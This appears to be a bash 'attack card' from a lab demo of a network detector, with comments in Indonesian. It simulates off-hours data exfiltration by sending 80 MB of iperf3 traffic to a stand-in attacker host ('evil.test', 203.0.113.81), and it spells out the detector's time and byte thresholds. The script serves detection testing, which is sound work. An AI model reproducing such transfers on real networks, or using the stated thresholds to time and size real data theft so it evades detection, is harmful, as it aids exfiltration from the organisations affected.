#!/usr/bin/env bash
# Kartu: Night upload — kirim file besar keluar di luar jam kerja.
#
# Detektor hanya menembak bila jam lokal (default Asia/Jakarta) di luar 06:00-22:00,
# DAN orig_bytes >= max(20 MB, 3 x p95) untuk pasangan (src, dst, port) itu.
# Karena itu ukuran default 80 MB: cukup di atas ambang 20 MB, dan jauh di atas
# baseline iperf normal. Jalankan kartu ini pada jam yang benar, bukan siang hari.
#
# Di dalam lab, `ext` (203.0.113.81) menjalankan `iperf3 -s -p 5201`.
set -euo pipefail

TARGET_IP="${TARGET_IP:-203.0.113.81}"   # ext (evil.test) di zona internet
TARGET_PORT="${TARGET_PORT:-5201}"
SIZE_MB="${SIZE_MB:-80}"
CONTAINER="${CONTAINER:-staff}"

hour=$(TZ=Asia/Jakarta date +%H)
if [ "$hour" -ge 6 ] && [ "$hour" -lt 22 ]; then
  echo "[night_upload] PERINGATAN: sekarang $(TZ=Asia/Jakarta date '+%H:%M') WIB, di dalam jam kerja (06-22)." >&2
  echo "[night_upload] Detektor night_upload sengaja tidak menembak di jam kerja." >&2
  echo "[night_upload] Untuk uji cepat, jalankan pada jam malam WIB atau pakai:" >&2
  echo "               sudo NIGHT_FORCE=1 bash scripts/demo/3-attack.sh night" >&2
fi

echo "[night_upload] mengirim ${SIZE_MB} MB dari $CONTAINER ke ${TARGET_IP}:${TARGET_PORT}"
docker exec "$CONTAINER" iperf3 -c "$TARGET_IP" -p "$TARGET_PORT" -n "${SIZE_MB}M"

echo "[night_upload] selesai; tunggu 1-2 siklus engine (10 s), lalu cek:"
echo "               docker exec engine python3 -c \"import json;[print(json.loads(l)['rule']) for l in open('/data/alerts.jsonl')]\""